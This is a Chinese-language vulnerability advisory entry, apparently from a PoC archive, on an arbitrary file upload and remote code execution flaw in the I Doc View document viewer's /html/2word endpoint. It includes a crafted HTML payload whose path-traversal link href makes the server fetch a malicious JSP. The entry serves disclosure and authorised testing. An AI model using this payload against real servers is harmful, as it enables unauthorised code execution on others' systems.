---
title: I Doc View任意文件上传漏洞
cve: ''
severity: 高危
type: 任意文件上传
vendor: ''
product: I Doc View
published: '2024-01-02'
poc: Public
language: http
source: https://github.com/wy876/POC/assets/139549762/736f7c0a-4f06-4170-805a-cf1580b69de3)
biupoc_url: https://poc.biu.life/ti/iwjfDQKiA9rSUg2zwrpoNndBtelkp5w2CJQdliAsPntq2EGXDXGqFyIuTCXCttMQG4esVFf1igZryXIKvw
references:
- https://www.ddpoc.com/DVB-2024-5853.html
---

# I Doc View任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iwjfDQKiA9rSUg2zwrpoNndBtelkp5w2CJQdliAsPntq2EGXDXGqFyIuTCXCttMQG4esVFf1igZryXIKvw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件上传
- **影响产品**：I Doc View
- **收录日期**：2024-01-02
- **PoC 状态**：Public

## 描述

I DOCVIEW是一个在线的文档查看器，其中的/html/2word接口因为处理不当，导致可以远程读取任意文件，通过这个接口导致服务器下载恶意的JSP进行解析，从而RCE。

## PoC

```http
## I Doc View任意文件上传漏洞

I DOC VIEW是一个在线的文档查看器，其中的/html/2word接口因为处理不当，导致可以远程读取任意文件，通过这个接口导致服务器下载恶意的JSP进行解析，从而RCE。



## POC构造

流程：携带恶意link[href]的html -> 远程获取  -> 解析出href -> 远程获取恶意文件



poc.html

```html



<!DOCTYPE html>

<html lang="en">

<head>

    <title>test</title>  

</head>

<body>

  <link href="/..\..\..\docview\poc.jsp">

</body>

</html>

```

然后构造 `..\..\..\docview\poc.jsp`  这个是文件

![image](https://github.com/wy876/POC/assets/139549762/736f7c0a-4f06-4170-805a-cf1580b69de3)



![image](https://github.com/wy876/POC/assets/139549762/73ab1c2a-ad91-40a3-96b0-0ca978fa9abe)



## 漏洞分析

```

https://mp.weixin.qq.com/s/lDqhDnZGXoRyp2IolQ2odg

https://mp.weixin.qq.com/s/mD4EcVmJ9QPmmMLh6KrZ0g

```
```

独立文件：[`pocs/2024/2024_i-doc-view任意文件上传漏洞.http`](../../pocs/2024/2024_i-doc-view任意文件上传漏洞.http)


## 参考链接

- 来源：https://github.com/wy876/POC/assets/139549762/736f7c0a-4f06-4170-805a-cf1580b69de3)
- https://www.ddpoc.com/DVB-2024-5853.html
